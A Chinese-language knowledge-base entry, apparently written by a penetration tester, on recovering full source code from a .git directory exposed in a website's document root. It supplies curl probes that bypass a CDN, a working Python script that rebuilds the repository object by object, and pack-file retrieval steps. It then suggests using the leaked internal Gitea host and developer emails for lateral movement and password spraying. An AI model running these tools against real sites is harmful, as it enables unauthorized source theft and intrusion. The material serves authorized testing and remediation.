# webroot 误发布 .git → dumb-HTTP 全量还原 + 私有 Git 远端/内部 Git 服务器泄露

> 通用定性手法见 kb `webroot-git-dir-anon-exposure-source-history-dump`（id=13882）；由 .git 还原到凭据 → 数据库见 `git-history-restore-hardcoded-mysql-cred-external-cloudsql-3`（id=10768）。
> 本条记录差异化场景：**远端仓库是私有（Gitea clone 401）**，clone 路线封死，只能走 objects 侧逐对象还原；且 logs 泄露的是**内部 Git 服务器**地址，可作横向入口。

## 1. 前置条件

- 站点把项目根目录直接作为 document root（CI `git pull` 到 webroot / 整包上传 dist），且 nginx/openresty 没有 `location ~ /\. { deny all; }`。
- 目标 443/80 可达，中间无拦 dotfile 的 WAF/CDN；零凭据，全程只读 GET。
- 同站可能只有部分实例带 .git（多市场/多节点），必须逐实例探，不能用一台 404 否定全族。
- CDN 前置时用 `--resolve` 钉源站（本例：域名 → 源站 IP，`Host` 保持业务域名）。

## 2. 定性四发（看状态码 + 字节数 + 正文首行，缺一不判成立）

```bash
H=<target>; IP=<源站IP>          # CDN 前置时必须 --resolve 到源站
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
for p in /.git/HEAD /.git/config /.git/refs/heads/master /.git/logs/HEAD; do
  curl -sk --noproxy '*' -A "$UA" --resolve "$H:443:$IP" \
       -o "out$(echo $p|tr / _)" -w "$p -> %{http_code} %{size_download}B\n" "https://$H$p"
done
# 伪 200 对照（必做：SPA rewrite 会把任意路径兜成首页）
curl -sk --noproxy '*' -A "$UA" --resolve "$H:443:$IP" -o /dev/null \
     -w 'rand -> %{http_code} %{size_download}B\n' "https://$H/zzz-rand-$RANDOM"
```

实测回显形态：

```
/.git/config  -> 200  346B
[remote "origin"]
	url = http://<REDACTED_GIT_HOST>/<org>/go-pay.git

/.git/HEAD    -> 200  23B    ref: refs/heads/master
/.git/logs/HEAD -> 200 3398B
0000... 972b38... author <REDACTED_DEV> <REDACTED_EMAIL>
	clone: from http://<INTERNAL_GIT_IP>:3000/client-web/go-pay.git
```

判据：
1. HEAD 正文 = `ref: refs/heads/<branch>`（40 位裸 hex 亦合法）；
2. config 是合法 git config 语法（`[core]` / `[remote "origin"]` / `url =`），不是 HTML；
3. `objects/xx/yyyy…` 返回 zlib 二进制，解压首行为 `<type> <size>`（blob/tree/commit）；
4. logs/HEAD 的 `clone: from <URL>` 与 config 的 origin 互相印证；随机路径对照为 404 或长度不同。

## 3. 全量还原（dumb-HTTP，逐对象）

私有远端（`git ls-remote`/clone 返回 401）时唯一可行路线：按 HEAD → refs → commit → tree → blob 递归取 loose object。

### 3.0 最快路线：先用 /.git/index 当文件清单

`GET /.git/index` 若 200（首四字节 `DIRC`，版本 v2），即可离线解析出**全部文件 path + blob sha**，跳过 tree 递归，直接逐 blob 取回：

```bash
curl -sk --noproxy '*' https://<target>/.git/index -o index.bin
# 头部: "DIRC" + version(4) + entry_count(4, 大端)
python3 - <<'PY'
import struct, os
d = open('index.bin','rb').read()
assert d[:4] == b'DIRC'
ver, n = struct.unpack('>II', d[4:12])
print('version', ver, 'entries', n)
i = 12
for _ in range(n):
    sha = d[i+40:i+60].hex()
    flags = struct.unpack('>H', d[i+60:i+62])[0]
    nl = flags & 0xfff
    name = d[i+62:i+62+nl].decode('utf-8','replace')
    print(sha, name)
    i += 62 + nl
    i += 8 - ((i - 12) % 8) if (i - 12) % 8 else 0   # 8 字节对齐填充
PY
# 然后逐个: curl -sk --noproxy '*' https://<target>/.git/objects/${sha:0:2}/${sha:2} -o obj.z && python3 -c "import zlib,sys;print(zlib.decompress(open('obj.z','rb').read()).split(b'\0',1)[1][:200])"
```

实测：index 14460B → 159 条目 → objects 159/159 全部 200 → 重建工作树 6,915,039B，同时 HEAD→commit 链给出 20 条提交历史。

### 3.1 只有 HEAD 时的 tree/blob 递归脚本

```bash
python3 dumbgit_export.py https://<target>/.git ./recovered
# 或者现成工具（覆盖 packed-refs / pack 文件）：
#   python3 GitHack.py https://<target>/.git/     ；arthaud/git-exporter 同理
```

脚本（本机已自测：本地 git 仓 + 静态服务器，2 commit / 3 文件完整还原）：

```python
#!/usr/bin/env python3
# 用法: python3 dumbgit_export.py https://host/.git ./recovered [UA]   （脚本已内置禁代理）
import os, sys, ssl, zlib, urllib.request, urllib.error

BASE = sys.argv[1].rstrip('/')
OUT = sys.argv[2] if len(sys.argv) > 2 else 'recovered'
UA = sys.argv[3] if len(sys.argv) > 3 else 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
CTX = ssl._create_unverified_context()
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                    urllib.request.HTTPSHandler(context=CTX))

def get(path, ok404=True):
    req = urllib.request.Request(f'{BASE}/{path}', headers={'User-Agent': UA})
    try:
        with OPENER.open(req, timeout=20) as r:
            return r.read()
    except urllib.error.HTTPError as e:
        if ok404 and e.code == 404:
            return None
        raise

def get_obj(sha):
    raw = get(f'objects/{sha[:2]}/{sha[2:]}')
    if raw is None:
        return None
    data = zlib.decompress(raw)
    header, body = data.split(b'\x00', 1)
    return header.split(b' ')[0].decode(), body

def parse_tree(body):
    out, i = [], 0
    while i < len(body):
        sp = body.index(b' ', i)
        mode = body[i:sp].decode()
        nul = body.index(b'\x00', sp)
        name = body[sp + 1:nul].decode('utf-8', 'replace')
        out.append((mode, name, body[nul + 1:nul + 21].hex()))
        i = nul + 21
    return out

def walk_dir(sha, prefix, seen):
    if sha in seen:
        return
    seen.add(sha)
    obj = get_obj(sha)
    if obj is None:
        print(f'[miss] tree {sha[:10]} (packed? 先拉 objects/pack/pack-*.pack)')
        return
    typ, body = obj
    if typ != 'tree':
        return
    for mode, name, csha in parse_tree(body):
        path = f'{prefix}{name}'
        if mode.startswith('40000'):
            walk_dir(csha, path + '/', seen)
        else:
            write_blob(csha, path)

def write_blob(sha, path):
    obj = get_obj(sha)
    if obj is None:
        print(f'[miss] blob {sha[:10]} {path}')
        return
    typ, body = obj
    full = os.path.join(OUT, path)
    os.makedirs(os.path.dirname(full) or OUT, exist_ok=True)
    with open(full, 'wb') as f:
        f.write(body)
    print(f'[file] {path} ({len(body)}B)')

def commit_chain(start):
    sha, chain = start, []
    while sha and len(chain) < 200:
        obj = get_obj(sha)
        if obj is None:
            break
        typ, body = obj
        if typ != 'commit':
            break
        text = body.decode('utf-8', 'replace')
        chain.append((sha, text))
        parent = None
        for line in text.splitlines():
            if line.startswith('parent '):
                parent = line.split()[1]
        sha = parent
    return chain

def main():
    os.makedirs(OUT, exist_ok=True)
    head = get('HEAD').decode().strip()
    print('[head]', head)
    sha = get(head.split(':', 1)[1].strip()).decode().strip() if head.startswith('ref:') else head
    print('[tip]', sha)
    for name in ('logs/HEAD', 'config'):
        data = get(name)
        if data:
            with open(os.path.join(OUT, '_' + name.replace('/', '_') + '.txt'), 'wb') as f:
                f.write(data)
    chain = commit_chain(sha)
    with open(os.path.join(OUT, '_commits.txt'), 'w', encoding='utf-8') as f:
        for csha, msg in chain:
            f.write(f'=== {csha} ===\n{msg}\n\n')
    print(f'[history] {len(chain)} commits')
    roots = [l.split()[1] for l in (chain[0][1].splitlines() if chain else []) if l.startswith('tree ')]
    seen = set()
    for t in roots:
        walk_dir(t, '', seen)

if __name__ == '__main__':
    main()
```

loose object 大量 404 时（对象被 gc 压进 pack）：

```bash
curl -sk --noproxy '*' https://<target>/.git/objects/info/packs     # 得 pack 名
curl -sk --noproxy '*' "https://<target>/.git/objects/pack/pack-<40hex>.pack" -o p.pack
curl -sk --noproxy '*' "https://<target>/.git/objects/pack/pack-<40hex>.idx"  -o p.idx
git index-pack p.pack && git unpack-objects < p.pack   # 或 index-pack + git cat-file
```

还原后优先看：`.env` / `config.php` / `appsettings*.json` / 支付与短信密钥 / `Dockerfile`、`docker-compose.yml`（内网拓扑）/ CI 配置 / 迁移 SQL（初始口令）。

## 4. 泄露升级方向（本条实测到的第二价值）

- config/logs 泄露的**内部 Git 服务器**（非公网域名，形如 `http://<内网IP>:3000`，Gitea 1.15.7）：作为横向资产登记并单独探（Gitea 版本 CVE、`/api/v1/user`、私有仓需认证）。
- 远端仓库为私有（匿名 `GET /api/v1/repos/<org>/<repo>` → 401）不代表没有收获：仓库归属、组织名、项目名、开发者邮箱已到手，可做用户名枚举 / 密码喷洒 / 供应链定位。
- 提交历史中的开发者邮箱 → 代码托管平台账号定位（GitHub/Gitea 同名搜索）。

## 5. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| /.git/* 403 或统一 404 兜底 | Cloudflare/Akamai 拦 dotfile | dig 找直连源站 IP，`--resolve` 直打 |
| 200 但正文是首页 HTML | SPA history rewrite | 随机路径对照，长度相同即否决 |
| HEAD 200、config 404 | 只上传了部分 .git | 仍可拿分支 + commit hash；继续试 objects/packed-refs |
| loose object 全 404 | objects 被 gc 成 pack 或 rsync 排除 | 试 `objects/info/packs` + pack 文件；都无则止步于仓库坐标/历史 |
| clone 远端 401 | 仓库私有 | 放弃 clone，走本文第 3 节对象还原 |
| 换 IP 全 404 | 多节点只有部分带 .git | 逐节点复测 |
| 脚本被代理污染（假 403/假 200） | 本机 TUN/系统代理 | 脚本内 ProxyHandler({})；curl 加 `--noproxy '*'` |

## 6. 还原完成度与止损判据（本题实测数据）

- 完成度：index 159 条目 → objects 159/159 全部取回 → 工作树 6,915,039B，提交历史 20 条，确认是**完整**还原而非仅文件清单，结论可写「源码全量泄露」。
- 源码审计结论（负面结论，避免误升级）：全量扫描该工作树后，仓库内容为纯静态营销前端（HTML/JS/CSS/图片），**未含 API 密钥、数据库口令、令牌、私钥**。
- 因此本条的正确定级是 **info-expose / medium**：价值在 ① 私有代码托管远端域名与内网 Gitea 坐标（代码托管面 + 内网横向入口）、② 两名开发者身份与邮箱（账号面/密码喷洒/供应链定位），**而不是**凭据泄露。
- 止损规则：只有确实扫到 `.env`/密钥/DB 口令才升级为凭据类高危；纯静态前端就如实写「无凭据」，否则会被评为夸大。